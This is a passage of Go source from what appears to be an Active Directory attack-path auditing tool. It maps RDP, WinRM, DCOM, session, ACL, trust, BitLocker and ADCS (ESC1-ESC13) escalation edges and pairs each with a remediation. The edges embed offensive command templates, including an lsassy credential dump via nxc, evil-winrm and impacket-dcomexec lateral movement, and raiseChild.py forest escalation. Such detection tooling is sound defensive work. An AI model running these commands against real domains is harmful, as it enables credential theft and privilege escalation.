			cmdf("xfreerdp3 /v:%s /u:'<user>' /p:'<pass>' /cert:ignore", hostName),
			"Restrict Remote Desktop Users membership on "+hostName)
		addHostPriv(psr, "CanPSRemote",
			"Member of Remote Management Users (WinRM) on "+hostName,
			cmdf("evil-winrm -i %s -u '<user>' -p '<pass>'", hostName),
			"Restrict Remote Management Users membership on "+hostName)
		addHostPriv(dcom, "ExecuteDCOM",
			"Member of Distributed COM Users on "+hostName,
			cmdf("impacket-dcomexec '<domain>/<user>:<pass>@%s'", hostName),
			"Restrict Distributed COM Users membership on "+hostName)
		for _, rawUser := range sessions {
			if tgtUser := resolveSessionUser(rawUser); tgtUser != "" && tgtUser != hostID {
				userName := nodeMap[tgtUser].Name
				addEdge(hostID, tgtUser, "HasSession", false, false,
					"Active logon session for "+userName+" on "+hostName,
					cmdf("nxc smb %s -u '<admin>' -p '<pass>' -M lsassy", hostName),
					"Avoid logging Tier-0 admins onto workstations; use Protected Users and Credential Guard")
			}
		}
	}
	dcLogon := logon.New(data)
	for i, dc := range data.DCs {
		id := dc.SID
		if id == "" {
			id = "DC:" + strings.ToUpper(dc.Hostname)
		}
		// On a DC the Remote Desktop Users group is not enough: the logon right is needed too.
		// Use both when the policies were read, instead of the group a host sweep lists.
		if grants, known := dcLogon.RemoteDesktop(i, func(s string) bool { return !isPriv(s) || md.foreignTo(s, dc.DN) }); known {
			dc.CanRDP = nil
			for _, g := range grants {
				dc.CanRDP = append(dc.CanRDP, g.SID)
			}
		}
		for _, sid := range dc.CanRDP {
			if sid == "" || sid == id || isPriv(sid) && !md.foreignTo(sid, dc.DN) {
				continue
			}
			addEdge(ensurePrincipalNode(sid, "", ""), id, "CanRDP", false, false,
				"Can log on to "+dc.Hostname+" over Remote Desktop; "+dcSessionProof,
				cmdf("xfreerdp3 /v:%s /u:'<user>' /p:'<pass>' /cert:ignore", dc.Hostname),
				"Allow only administrators to log on to domain controllers")
		}
		emitHostAccess(id, dc.Hostname, dc.LocalAdmins, nil, dc.CanPSRemote, dc.ExecuteDCOM, dc.ActiveSessions)
	}
	for _, c := range data.Computers {
		if dcDNs[strings.ToLower(c.DN)] {
			continue
		}
		id := c.SID
		if id == "" {
			id = "COMP:" + strings.ToUpper(c.Name)
		}
		hostLabel := c.DNSHostName
		if hostLabel == "" {
			hostLabel = c.Name
		}
		emitHostAccess(id, hostLabel, c.LocalAdmins, c.CanRDP, c.CanPSRemote, c.ExecuteDCOM, c.ActiveSessions)
	}
	emitShareCredentialEdges(data, samToAccountID, isPriv, func(sid string) string { return ensurePrincipalNode(sid, "", "") }, addEdge)
	// A BloodHound import records OU and GPO owners in data.ACLs; a live LDAP scan stores them on
	// the OU and GPO themselves. Use whichever is there.
	ownerOf := func(dn, own string) string {
		if o := ownerByDN[strings.ToLower(dn)]; o != "" {
			return o
		}
		return own
	}
	for _, ou := range data.OUs {
		id := "OU:" + strings.ToUpper(ou.DN)
		emitACLAttackEdges(id, ou.Name, "ou", ou.ACEs, ownerOf(ou.DN, ou.OwnerSID))
	}
	for _, gpo := range data.GPOs {
		id := "GPO:" + strings.Trim(strings.ToUpper(gpo.GUID), "{}")
		emitACLAttackEdges(id, gpo.Name, "gpo", gpo.ACEs, ownerOf(gpo.DN, gpo.OwnerSID))
	}

	// GPO-derived edges: WriteGPLink (OUs, domain root, sites), site GPLink edges, and local
	// group edges from Restricted Groups / GPP (see gpo_edges.go).
	fgc := &fgCtx{data: data, g: g, nodeMap: nodeMap, domainSID: domainSID, domainFQDN: domainFQDN,
		addNode: addNode, addEdge: addEdge, ensure: ensurePrincipalNode, acePrincipal: acePrincipal, skip: skipOn}
	if data.Domain != nil {
		fgc.domID = domainSID
		if fgc.domID == "" {
			fgc.domID = "DOMAIN:" + domainFQDN
		}
	}
	fgEmitWriteGPLinkEdges(fgc, gpoByGUID)
	fgEmitGPOLocalGroupEdges(fgc)
	fgEmitGPOAppliesToEdges(fgc, gpoByGUID, protectedIDs)

	// Inheritable delegations on OUs and the domain root (often inherit-only, so absent from the
	// container's own effective ACEs). An unscoped
	// GenericAll/GenericWrite/WriteDacl/WriteOwner flows to every descendant: model it as
	// BloodHound does, an edge to the container marked as applying to descendants, with its
	// Contains edges carrying it down. Scoped (InheritedObjectType) or attribute/extended-right
	// grants become direct edges to the matching descendants. Protected objects never inherit.
	emitInheritable := func(boxID, boxDN, boxKind, boxLabel, boxName string, aces []model.ACE) {
		suffix := "," + strings.ToLower(boxDN)
		var descendants []*Node
		descLoaded := false
		for _, ace := range expandPropertySets(aces) {
			if !ace.IsAllow || skipOn(ace.PrincipalSID, boxDN) {
				continue
			}
			srcID := acePrincipal(boxID, ace)
			scope := strings.TrimSpace(ace.InheritedObjectType)
			// An inherit-only ACE on the domain root grants nothing on the domain object itself, so it
			// becomes control of the top-level objects instead (OUs carry it further down through
			// Contains), never an edge to the Tier-0 domain node. The same goes for the Domain
			// Controllers OU, Tier-0 whatever is in it: only a DC that inherits makes it a route.
			topOnly := false
			if scope == "" && nodeMap[boxID].IsTier0 && ace.InheritOnly && goGenericControlKind(ace) != "" {
				topOnly = true
			} else if scope == "" {
				if kind := goGenericControlKind(ace); kind != "" {
					_, rem := classifyACE(boxKind, boxName, ace)
					addEdge(srcID, boxID, kind, true, true,
						fmt.Sprintf("Inheritable %s ACE on %s %s applies to every descendant object", kind, boxLabel, boxName),
						"", rem)
					continue
				}
			}
			if !descLoaded {
				descLoaded = true
				for _, nid := range goSortedNodeIDs(nodeMap) {
					n := nodeMap[nid]
					if n.DN == "" || protectedIDs[n.ID] {
						continue
					}
					// ACEs stop at the domain boundary: a child domain's DN also ends in its parent's.
					rel, below := strings.CutSuffix(strings.ToLower(n.DN), suffix)
					if !below || strings.HasPrefix(rel, "dc=") || strings.Contains(rel, ",dc=") {
						continue
					}
					switch n.Kind {
					case "User", "Computer", "Group", "GMSA", "OU":
						descendants = append(descendants, n)
					}
				}
			}
			for _, child := range descendants {
				if !goClassMatches(scope, child.Kind) {
					continue
				}
				if topOnly && underOU(child.DN, boxDN) {
					continue
				}
				childKind := strings.ToLower(child.Kind)
				if childKind == "gmsa" {
					childKind = "user"
				}
				kind, rem := classifyACE(childKind, child.Name, ace)
				if kind == "" || kind == "Enroll" {
					continue
				}
				addEdge(srcID, child.ID, kind, true, true,
					aceProof(kind, child.ID, fmt.Sprintf("%s ACE inherited from %s %s (%s)", strings.Join(ace.Rights, "|"), boxLabel, boxName, goScopeLabel(scope))),
					"", rem)
			}
		}
	}
	for _, ou := range data.OUs {
		emitInheritable("OU:"+strings.ToUpper(ou.DN), ou.DN, "ou", "OU", ou.Name, ou.InheritableACEs)
	}
	for _, o := range data.ACLs {
		if o.ObjectType != "domain" && o.ObjectType != "container" || len(o.InheritableACEs) == 0 {
			continue
		}
		if id := dnToID[strings.ToLower(o.ObjectDN)]; id != "" {
			emitInheritable(id, o.ObjectDN, o.ObjectType, o.ObjectType, nodeMap[id].Name, o.InheritableACEs)
		}
	}

	// BitLocker recovery password exposure edges (msFVE-RecoveryInformation -> owning Computer)
	for _, bl := range data.BitLockerRecoveryACLs {
		compDN := parentDNOf(bl.ObjectDN)
		if compDN == "" {
			continue
		}
		tgtID := dnToID[strings.ToLower(compDN)]
		tgtName := shortDNName(compDN)
		if tgtID == "" {
			tgtID = "COMP:" + strings.ToUpper(strings.TrimSuffix(tgtName, "$"))
			addNode(Node{
				ID:      tgtID,
				Kind:    "Computer",
				Name:    strings.ToUpper(tgtName + "." + domainFQDN),
				DN:      compDN,
				Domain:  domainFQDN,
				Enabled: true,
			})
		} else if n := nodeMap[tgtID]; n != nil {
			tgtName = n.Name
		}
		// msFVE-RecoveryPassword is a confidential attribute: reading it takes ReadProperty and
		// Control Access on it (or on the whole object), possibly from two ACEs, or full control.
		// This is the test kad-cfg-034 uses. 43061ac1-... is the attribute; the
		// msFVE-RecoveryInformation class GUID (ea715d30-...) only appears as the inherited
		// object type.
		type blGrant struct {
			read, ctrl, full bool
			ace              model.ACE // the first ACE seen, for the node's name and type
			explicit         bool      // some ACE that grants it is not inherited
		}
		grants := map[string]*blGrant{}
		var order []string
		for _, ace := range bl.ACEs {
			if !ace.IsAllow || ace.PrincipalSID == "" ||
				(dcSIDs[ace.PrincipalSID] || isPriv(ace.PrincipalSID)) && !md.foreignTo(ace.PrincipalSID, bl.ObjectDN) {
				continue
			}
			m := ace.AccessMask
			ot := strings.ToLower(ace.ObjectType)
			onAttr := ot == "" || strings.Contains(ot, "43061ac1-c8ad-4ccc-b785-2bfac20fc60a")
			full := m&0x10000000 != 0 || m&0xF01FF == 0xF01FF
			read := onAttr && m&(0x10|0x80000000) != 0
			ctrl := onAttr && m&0x100 != 0
			if !full && !read && !ctrl {
				continue
			}
			g := grants[ace.PrincipalSID]
			if g == nil {
				g = &blGrant{ace: ace}
				grants[ace.PrincipalSID] = g
				order = append(order, ace.PrincipalSID)
			}
			g.full, g.read, g.ctrl = g.full || full, g.read || read, g.ctrl || ctrl
			g.explicit = g.explicit || !ace.IsInherited
		}
		for _, sid := range order {
			g := grants[sid]
			if !g.full && !(g.read && g.ctrl) {
				continue
			}
			ace := g.ace
			srcID := ensurePrincipalNode(ace.PrincipalSID, ace.PrincipalName, ace.PrincipalType)
			addEdge(srcID, tgtID, "ReadBitLockerRecovery", true, !g.explicit,
				"Readable msFVE-RecoveryInformation password for "+tgtName,
				"",
				"Restrict ReadProperty on msFVE-RecoveryInformation objects to Tier-0 administrators only")
		}
	}

	// Trust relationships. Access flows opposite to the trust: when this domain trusts the
	// partner (outbound, bit 2) the partner's principals can reach us, so the edge runs
	// partner -> us; inbound (bit 1) gives us -> partner. A disabled trust (direction 0) gives no
	// edge. Inside a forest (WITHIN_FOREST 0x20) there is no SID filtering boundary at all. Across
	// forests or for external trusts, SID-history injection only works when filtering is off: an
	// external trust without QUARANTINED_DOMAIN (0x4), or a forest trust (0x8) with
	// TREAT_AS_EXTERNAL (0x40, SID history enabled). Our trusted-domain object only says how we
	// filter SIDs coming from the partner, so a SpoofSIDHistory edge (BloodHound's name for it;
	// KeylineAD called it CrossForestTrust before) is only ever partner -> us.
	if domTargetID := domainSID; domTargetID != "" || data.Domain != nil {
		if domTargetID == "" {
			domTargetID = "DOMAIN:" + domainFQDN
		}
		for _, tr := range data.Trusts {
			if tr.TrustDirection == 0 {
				continue
			}
			domTargetID, domainFQDN := domTargetID, domainFQDN
			if tr.SourceDomainSID != "" {
				domTargetID = strings.ToUpper(tr.SourceDomainSID)
				domainFQDN = strings.ToUpper(tr.SourceDomain)
			}
			partnerFQDN := goTrustPartnerName(tr)
			if partnerFQDN == "" {
				continue
			}
			partnerID := tr.PartnerSID
			if partnerID == "" {
				partnerID = "DOMAIN:" + strings.ToUpper(partnerFQDN)
			}
			if partnerID == domTargetID {
				continue
			}
			addNode(Node{
				ID:     partnerID,
				Kind:   "Domain",
				Name:   strings.ToUpper(partnerFQDN),
				DN:     dnFromFQDN(partnerFQDN),
				Domain: strings.ToUpper(partnerFQDN),
				// Every domain root is Tier-0 (BloodHound's "Domain root object" selector),
				// including a trusted domain the input did not collect.
				IsTier0: true,
				Enabled: true,
				Props: map[string]any{
					"trustDirection":  tr.TrustDirection,
					"trustAttributes": tr.TrustAttributes,
					"trustType":       tr.TrustType,
					"flatName":        tr.FlatName,
				},
			})
			inbound := tr.TrustDirection&1 != 0  // partner trusts us: we can reach the partner
			outbound := tr.TrustDirection&2 != 0 // we trust the partner: the partner can reach us
			attrs := fmt.Sprintf("0x%x", tr.TrustAttributes)
			if tr.TrustAttributes&0x20 != 0 {
				if outbound {
					addEdge(partnerID, domTargetID, "SameForestTrust", false, false,
						"Intra-forest trust (trustAttributes="+attrs+"): "+domainFQDN+" trusts "+strings.ToUpper(partnerFQDN)+"; the forest is the security boundary, so ExtraSids (Enterprise Admins RID 519) crosses it",
						cmdf("raiseChild.py '%s/Administrator:<pass>'", strings.ToLower(partnerFQDN)),
						"Treat every domain in the forest as Tier-0: a compromise of any DC compromises the forest")
				}
				if inbound {
					addEdge(domTargetID, partnerID, "SameForestTrust", false, false,
						"Intra-forest trust (trustAttributes="+attrs+"): "+strings.ToUpper(partnerFQDN)+" trusts "+domainFQDN+"; ExtraSids crosses domains inside a forest",
						cmdf("raiseChild.py '%s/Administrator:<pass>'", strings.ToLower(domainFQDN)),
						"Treat every domain in the forest as Tier-0: a compromise of any DC compromises the forest")
				}
				continue
			}
			if tr.TrustType == 3 || tr.TrustType == 4 {
				continue // MIT Kerberos / DCE realms carry no AD authorization data
			}
			forest := tr.TrustAttributes&0x8 != 0
			var noFilter bool
			var why string
			if forest {
				noFilter = tr.TrustAttributes&0x40 != 0
				why = "forest trust with TREAT_AS_EXTERNAL (0x40): SID history is honoured, so SIDs with RID >= 1000 cross the trust"
			} else {
				noFilter = tr.TrustAttributes&0x4 == 0
				why = "external trust without QUARANTINED_DOMAIN (0x4): SID filtering is off"
			}
			// AbuseTGTDelegation: the partner trusts us, so our DCs authenticate to its hosts, and
			// our side of the trust lets TGTs be delegated across it (0x800). Whoever controls the
			// partner coerces one of our DCs to an unconstrained-delegation host there and keeps
			// the DC's TGT. NO_TGT_DELEGATION (0x200) and quarantine (0x4) switch it off again.
			if inbound && tr.TrustAttributes&0x800 != 0 && tr.TrustAttributes&(0x4|0x200) == 0 {
				addEdge(partnerID, domTargetID, "AbuseTGTDelegation", false, false,
					strings.ToUpper(partnerFQDN)+" trusts "+domainFQDN+" and the trust has CROSS_ORGANIZATION_ENABLE_TGT_DELEGATION (0x800, trustAttributes="+attrs+"): a DC of "+domainFQDN+" coerced to an unconstrained-delegation host in "+strings.ToUpper(partnerFQDN)+" leaves its TGT there",
					coerceDCPoC(cmdf("an unconstrained-delegation host in %s", partnerFQDN), shellCmd("<that_host>"), strings.ToLower(domainFQDN)),
					"Disable TGT delegation across the trust: netdom trust "+shellSafe(strings.ToLower(domainFQDN))+" /domain:"+shellSafe(strings.ToLower(partnerFQDN))+" /EnableTGTDelegation:No")
			}
			if noFilter && outbound {
				addEdge(partnerID, domTargetID, "SpoofSIDHistory", false, false,
					domainFQDN+" trusts "+strings.ToUpper(partnerFQDN)+" (trustAttributes="+attrs+"); "+why,
					ticketPoC(strings.ToLower(partnerFQDN), tr.PartnerSID, domTargetID),
					"Enable SID filtering (netdom trust /quarantine:yes for external trusts) and clear TREAT_AS_EXTERNAL / SID history on forest trusts (netdom trust /enablesidhistory:no)")
			}
		}
	}

	// ADCS Nodes & ESC Escalation Edges
	domTargetID := domainSID
	if domTargetID == "" && data.Domain != nil {
		domTargetID = "DOMAIN:" + domainFQDN
	}
	groupsOf := adcs.GroupClosure(data)
	// lowPrivEnrollers: non-Tier-0 principals holding an enrollment right on the template.
	lowPrivEnrollers := func(tmpl model.CertTemplate) (map[string]string, map[string]model.ACE) {
		names := map[string]string{}
		aces := map[string]model.ACE{}
		for _, ace := range tmpl.ACEs {
			sid := ace.PrincipalSID
			if !adcs.EnrollRight(ace) || sid == "" || (dcSIDs[sid] || isPriv(sid)) && !md.foreignTo(sid, tmpl.DN) || adcs.ReadOnlyDCGroup(sid) {
				continue
			}
			switch sid {
			case "S-1-5-10", "S-1-3-0", "S-1-3-4", "S-1-5-9", "S-1-5-18":
				continue
			}
			names[sid] = ace.PrincipalName
			aces[sid] = ace
		}
		return names, aces
	}
	// templateControllers: non-Tier-0 principals that can rewrite the template (ESC4).
	templateControllers := func(tmpl model.CertTemplate) map[string]string {
		out := map[string]string{}
		for _, ace := range tmpl.ACEs {
			if !ace.IsAllow || ace.PrincipalSID == "" ||
				(dcSIDs[ace.PrincipalSID] || isPriv(ace.PrincipalSID)) && !md.foreignTo(ace.PrincipalSID, tmpl.DN) {
				continue
			}
			kind, _ := classifyACE("template", tmpl.Name, ace)
			switch kind {
			case "GenericAll", "GenericWrite", "WriteDacl", "WriteOwner", "WriteProperty":
				out[ace.PrincipalSID] = ace.PrincipalName
			}
		}
		if tmpl.OwnerSID != "" && !skipOn(tmpl.OwnerSID, tmpl.DN) {
			out[tmpl.OwnerSID] = ""
		}
		return out
	}
	// clientAuthTemplate reports whether low-privileged users can enroll in a template that is
	// good for domain logon at this CA, which ESC6 (arbitrary SAN on any request) needs.
	esc6Enrollers := func(ca model.CertificateAuthority) []string {
		seen := map[string]bool{}
		for _, tmpl := range data.CertTemplates {
			if tmpl.RequiresManagerApproval || tmpl.AuthorizedSignatures > 0 || !hasAuthEKU(adcs.EffectiveEKUs(tmpl)) {
				continue
			}
			if !adcs.SANAccepted(data, ca, tmpl) {
				continue
			}
			published := false
			for _, tc := range adcs.TemplateCAs(data, tmpl) {
				if strings.EqualFold(tc.Name, ca.Name) {
					published = true
					break
				}
			}
			if !published {
				continue
			}
			names, _ := lowPrivEnrollers(tmpl)
			only := model.ScanData{CAs: []model.CertificateAuthority{ca}, NTAuthCollected: data.NTAuthCollected, NTAuthThumbprints: data.NTAuthThumbprints}
			one := tmpl
			one.PublishedOnCAs = []string{ca.Name}
			allowed, _ := adcs.Enrollment(&only, one, true, names, groupsOf)
			for sid := range allowed {
				seen[sid] = true
			}
		}
		return goSortedKeys(seen)
	}

	var caIDs []string
	for _, ca := range data.CAs {
		caID := "CA:" + strings.ToUpper(ca.Name)
		addNode(Node{
			ID:      caID,
			Kind:    "EnterpriseCA",
			Name:    ca.Name,
			DN:      ca.DN,
			Domain:  domainFQDN,
			IsTier0: true,
			Enabled: true,
			Props: map[string]any{
				"dnsName": ca.DNSName,
				"esc6":    ca.ArbitrarySANAllowed,
				"esc16":   ca.SIDSecurityExtensionDisabled,
			},
		})
		if !ca.RootOnly {
			caIDs = append(caIDs, caID)
		}
		emitACLAttackEdges(caID, ca.Name, "ca", ca.ACEs, ownerByDN[strings.ToLower(ca.DN)])

		// ESC7: ManageCA (CA_ACCESS_ADMIN 0x1) / ManageCertificates (CA_ACCESS_OFFICER 0x2) live
		// in the CA's own security descriptor, not in the AD object's DACL.
		caDenied := map[string]uint32{}
		for _, ace := range ca.CASecurityACEs {
			if !ace.IsAllow {
				caDenied[ace.PrincipalSID] |= ace.AccessMask
			}
		}
		for _, ace := range ca.CASecurityACEs {
			if !ace.IsAllow || skipOn(ace.PrincipalSID, ca.DN) || ace.PrincipalType == "Computer" {
				continue
			}
			// A computer's own local Administrators group (<host SID>-544) runs the CA it
			// hosts by default; the host is Tier-0, so this is not an ESC7 path.
			if host := strings.TrimSuffix(ace.PrincipalSID, "-544"); host != ace.PrincipalSID {
				if hn := nodeMap[host]; hn != nil && hn.Kind == "Computer" {
					continue
				}
			}
			m := ace.AccessMask &^ caDenied[ace.PrincipalSID]
			if m&0x3 == 0 {
				continue
			}
			right := "ManageCA"
			if m&0x1 == 0 {
				right = "ManageCertificates"
			}
			srcID := ensurePrincipalNode(ace.PrincipalSID, ace.PrincipalName, ace.PrincipalType)
			addEdge(srcID, caID, "ESC7", true, false,
				right+" right in the security descriptor of CA "+ca.Name,
				manageCAPoC(nodeMap[srcID], ca.Name),
				"Remove ManageCA/ManageCertificates rights for non-Tier0 principals on CA "+ca.Name)
		}

		// CA-level ESCs end in domain logon with the issued certificate, which
		// DCs only accept from CAs in the NTAuth store.
		ntauth := adcs.NTAuthTrusted(data, ca)
		if ca.ArbitrarySANAllowed && ntauth && domTargetID != "" {
			for _, sid := range esc6Enrollers(ca) {
				srcID := ensurePrincipalNode(sid, "", "")
				addEdge(srcID, caID, "ESC6", true, false,
					"CA sets EDITF_ATTRIBUTESUBJECTALTNAME2 (any request may carry a SAN) and this principal can enroll in a client-authentication template it publishes",
					adminCertPoC(signInAs(nodeMap[srcID]), cmdf("-ca '%s' -template User", ca.Name), nodeDomain(nodeMap[caID])),
					"Disable EDITF_ATTRIBUTESUBJECTALTNAME2 on CA policy EditFlags")
			}
		}
		// ESC8 (web enrollment) and ESC11 (RPC) are relay attacks: they need a computer that can
		// be coerced, NTLM that is not refused and a template that computer can enroll in. The
		// relay package checks all of that and emits CoerceAndRelayNTLMToADCS(RPC) edges below;
		// a blanket Domain Users -> CA edge here gave every user a Tier-0 path even where
		// nothing could be relayed. The ESC8/ESC11 rules still report the CA setting itself.
	}

	forests := map[string]bool{}
	for _, tmpl := range data.CertTemplates {
		forests[adcs.ForestOf(tmpl.DN)] = true
	}
	esc4At := map[string]*esc4Edge{}
	for _, tmpl := range data.CertTemplates {
		tmplID := "TMPL:" + strings.ToUpper(tmpl.Name)
		if f := adcs.ForestOf(tmpl.DN); len(forests) > 1 && f != "" {
			tmplID += "@" + strings.ToUpper(f) // every forest has its own "User" template
		}
		ekus := adcs.EffectiveEKUs(tmpl)
		addNode(Node{
			ID:      tmplID,
			Kind:    "CertTemplate",
			Name:    tmpl.Name,
			DN:      tmpl.DN,
			Domain:  domainFQDN,
			IsTier0: false,
			Enabled: !data.PublishedTemplatesCollected || len(tmpl.PublishedOnCAs) > 0,
			Props: map[string]any{
				"enrolleeSuppliesSubject": tmpl.EnrolleeSuppliesSubject,
				"requiresManagerApproval": tmpl.RequiresManagerApproval,
				"ekus":                    ekus,
				"minKeySize":              tmpl.MinKeySize,
				"publishedOnCAs":          tmpl.PublishedOnCAs,
			},
		})
		emitACLAttackEdges(tmplID, tmpl.Name, "template", tmpl.ACEs, tmpl.OwnerSID)

		if data.PublishedTemplatesCollected && len(tmpl.PublishedOnCAs) == 0 {
			continue
		}

		targetCAIDs := caIDs
		caNameArg := shellCmd("'<ca_name>'")
		if len(tmpl.PublishedOnCAs) > 0 {
			targetCAIDs = make([]string, 0, len(tmpl.PublishedOnCAs))
			for _, cn := range tmpl.PublishedOnCAs {
				targetCAIDs = append(targetCAIDs, "CA:"+strings.ToUpper(cn))
			}
			caNameArg = cmdf("'%s'", tmpl.PublishedOnCAs[0])
		}
		keySizeFlag := shellCmd("")
		if tmpl.MinKeySize > 2048 {
			keySizeFlag = cmdf(" -key-size %d", tmpl.MinKeySize)
		}
		request := cmdf("-ca %s -template '%s'%s", caNameArg, tmpl.Name, keySizeFlag)

		// ESC4: a non-privileged principal can rewrite this published template into ESC1. It
		// still has to enroll at a publishing CA that is in NTAuth, so gate it like ESC1. The
		// edge runs from each such principal straight to the CA, as BloodHound's ADCSESC4 does:
		// hung on the template node, it was also open to everyone with an Enroll edge into that
		// node, though enrolling does not let anyone rewrite the template.
		controllers := templateControllers(tmpl)
		for _, sid := range slices.Sorted(maps.Keys(controllers)) {
			allowed, cas := adcs.Enrollment(data, tmpl, true, map[string]string{sid: controllers[sid]}, groupsOf)
			if len(allowed) == 0 {
				continue
			}
			srcID := ensurePrincipalNode(sid, controllers[sid], "")
			for _, caID := range caIDsFor(cas, targetCAIDs) {
				if e := esc4At[srcID+"|"+caID]; e != nil {
					e.alsoRewrites(g, tmpl.Name)
					continue
				}
				esc4At[srcID+"|"+caID] = &esc4Edge{at: len(g.Edges)}
				addEdge(srcID, caID, "ESC4", true, false,
					fmt.Sprintf("ESC4: %s can modify template %s, published on an NTAuth CA, and reconfigure it into ESC1", nodeMap[srcID].Name, tmpl.Name),
					rewriteTemplatePoC(signInAs(nodeMap[srcID]), nodeMap[tmplID], request),
					"Restrict WriteDacl/WriteOwner/WriteProperty/GenericAll on template "+tmpl.Name+" to Tier-0")
			}
		}

		// Detect ESC1 / ESC2 / ESC3 enrollment edges from non-priv enrollees
		if !tmpl.RequiresManagerApproval && tmpl.AuthorizedSignatures == 0 {
			isESC1 := tmpl.EnrolleeSuppliesSubject && hasAuthEKU(ekus)
			isESC2 := len(ekus) == 0 || hasOID(ekus, "2.5.29.37.0")
			isESC3 := hasOID(ekus, "1.3.6.1.4.1.311.20.2.1")
			if isESC1 || isESC2 || isESC3 {
				escKind := "ESC1"
				if !isESC1 && isESC2 {
					escKind = "ESC2"
				} else if !isESC1 && isESC3 {
					escKind = "ESC3"
				}
				// Only principals that can enroll in the template AND at a
				// publishing CA in NTAuth get an edge, and only to those CAs.
				names, aces := lowPrivEnrollers(tmpl)
				allowed, cas := adcs.Enrollment(data, tmpl, true, names, groupsOf)
				escCAIDs := caIDsFor(cas, targetCAIDs)
				for _, sid := range goSortedKeys(allowed) {
					ace := aces[sid]
					srcID := ensurePrincipalNode(sid, ace.PrincipalName, ace.PrincipalType)
					addEdge(srcID, tmplID, "Enroll", true, ace.IsInherited,
						"Certificate-Enrollment right on template "+tmpl.Name+" and at CA "+strings.Join(cas, ", "), "", "")
				}
				if len(allowed) > 0 {
					for _, caID := range escCAIDs {
						addEdge(tmplID, caID, escKind, false, false,
							fmt.Sprintf("%s: template %s can mint privileged auth cert", escKind, tmpl.Name),
							templatePoC(escKind, nodeMap[tmplID], request, caNameArg),
							"Disable EnrolleeSuppliesSubject, enable Manager Approval, or restrict Enroll ACL")
					}
				}
			}
		}

		// Detect ESC13 - issuance policy linked to AD group (msDS-OIDToGroupLink)
		if len(tmpl.LinkedGroups) > 0 && !tmpl.RequiresManagerApproval && tmpl.AuthorizedSignatures == 0 && hasAuthEKU(ekus) {
			names, aces := lowPrivEnrollers(tmpl)
			allowed, _ := adcs.Enrollment(data, tmpl, true, names, groupsOf)
			for _, sid := range goSortedKeys(allowed) {
				ace := aces[sid]
				srcID := ensurePrincipalNode(sid, ace.PrincipalName, ace.PrincipalType)
				addEdge(srcID, tmplID, "Enroll", true, ace.IsInherited,
					"Certificate-Enrollment right on ESC13 template "+tmpl.Name, "", "")
				for _, grpDN := range tmpl.LinkedGroups {
					grpID := dnToID[strings.ToLower(grpDN)]
					if grpID == "" && strings.HasPrefix(strings.ToUpper(grpDN), "S-1-") {
						grpID = ensurePrincipalNode(grpDN, "", "Group") // linked group known only by SID
					}
					if grpID == "" {
						grpID = "GROUP:" + strings.ToUpper(shortDNName(grpDN))
						addNode(Node{
							ID:      grpID,
							Kind:    "Group",
							Name:    qualifyName(shortDNName(grpDN), domainFQDN),
							DN:      grpDN,
							Domain:  domainFQDN,
							Enabled: true,
						})
					}
					addEdge(tmplID, grpID, "ESC13", false, false,
						fmt.Sprintf("ESC13: %s issuance policy maps to group %s", tmpl.Name, shortDNName(grpDN)),
						groupCertPoC(nodeMap[tmplID], request),
						"Remove msDS-OIDToGroupLink or restrict template enrollment permissions")
				}
			}
		}
	}

	// dMSA edges (Windows Server 2025): BadSuccessor rights, migrated dMSAs and their password
	// readers. See internal/dmsa for the conditions.
	fdEmitDMSAEdges(data, domTargetID, domainFQDN, fdGraphOps{
		node: func(dmsaDN, sam string) string {
			id := dnToID[strings.ToLower(dmsaDN)]
			if id == "" {
				id = "DMSA:" + strings.ToUpper(sam)
				addNode(Node{ID: id, Kind: "GMSA", Name: qualifyName(sam, domainFQDN), DN: dmsaDN,
					Domain: domainFQDN, Enabled: true, Props: map[string]any{"isDmsa": true}})
			} else if n := nodeMap[id]; n != nil {
				if n.Props == nil {
					n.Props = map[string]any{}
				}
				n.Props["isDmsa"] = true
			}
			return id
		},
		lookup:    func(dn string) string { return dnToID[strings.ToLower(dn)] },
		principal: func(sid, name string) string { return ensurePrincipalNode(sid, name, "") },
		edge:      addEdge,
	})

	// Coerce-and-relay NTLM edges (BloodHound CE edge names): any authenticated
	// user can coerce a computer and relay its machine account somewhere that
	// accepts it, ending in control of the target computer.
	if relayPaths, _ := relay.Paths(data); len(relayPaths) > 0 {
		authUsers := ensurePrincipalNode("S-1-5-11", "NT AUTHORITY\\Authenticated Users", "Group")
		for _, p := range relayPaths {
			tgtID := p.TargetSID
			if nodeMap[tgtID] == nil {
				continue
			}
			poc, rem := relayEdgeText(p)
			addEdge(authUsers, tgtID, p.Kind, false, false, p.Explanation, poc, rem)
		}
	}

	pc.containsEdges()
	pc.wellKnownLinks()
	pc.sidHistoryEdges()
	pc.shadowPrincipalEdges()
	pc.standaloneMSAEdges()
	pc.coerceToTGTEdges()
	pc.dcsyncEdges()
	pc.tierZero()
	pc.goldenCertEdges()
	pc.weakMappingEdges()

	for _, id := range goSortedNodeIDs(nodeMap) {
		n := nodeMap[id]
		g.Nodes = append(g.Nodes, *n)
		if n.IsTier0 {
			g.Stats.Tier0Nodes++
		}
	}
	g.Stats.TotalNodes = len(g.Nodes)
	g.Stats.TotalEdges = len(g.Edges)
	return g
}

// esc4Edge is the one ESC4 edge a principal has to a CA. Its evidence and command name the first
// template it can rewrite; the others are listed after it.
type esc4Edge struct{ at, more int }

func (e *esc4Edge) alsoRewrites(g *Graph, tmpl string) {
	const maxListed = 5
	sep := ", "
	if e.more == 0 {
		sep = "; it can also modify "
	}
	if e.more++; e.more > maxListed {
		if e.more == maxListed+1 {
			g.Edges[e.at].Proof += " and more"
		}
		return
	}
	g.Edges[e.at].Proof += sep + tmpl
}

// aceKindTargets lists the object kinds on which a property or extended right does anything. Any
// of them can be set on any object, and inheritable delegations at the domain root or an OU also
// appear on that container, but "reset password" on a group or an OU, for example, has no effect.
var aceKindTargets = map[string][]string{
	"ForceChangePassword":        {"user", "computer", "gmsa"},
	"AllExtendedRights":          {"user", "computer", "gmsa", "domain"},
	"ReadLAPSPassword":           {"computer"},
	"AddKeyCredentialLink":       {"user", "computer", "gmsa"},
	"WriteAltSecurityIdentities": {"user", "computer", "gmsa"},
	"WriteAccountRestrictions":   {"user", "computer", "gmsa"},
	"WriteSPN":                   {"user"}, // pays off only if a password can be cracked
	"AddMember":                  {"group"},
	"GetChanges":                 {"domain"},
	"GetChangesAll":              {"domain"},
}

// classifyACE names the attack edge an ACE gives on a target, or returns "" when it gives none.
func classifyACE(targetKind, targetName string, ace model.ACE) (kind, rem string) {
	// One ACE can hold several rights. When the first right found does nothing on this kind of
	// object (all extended rights on a group), the rest of the mask may still matter (Self on a
	// group is AddSelf), so drop that right's bit and look again.
	for range 3 {
		kind, rem = classifyACERights(targetKind, targetName, ace)
		targets, limited := aceKindTargets[kind]
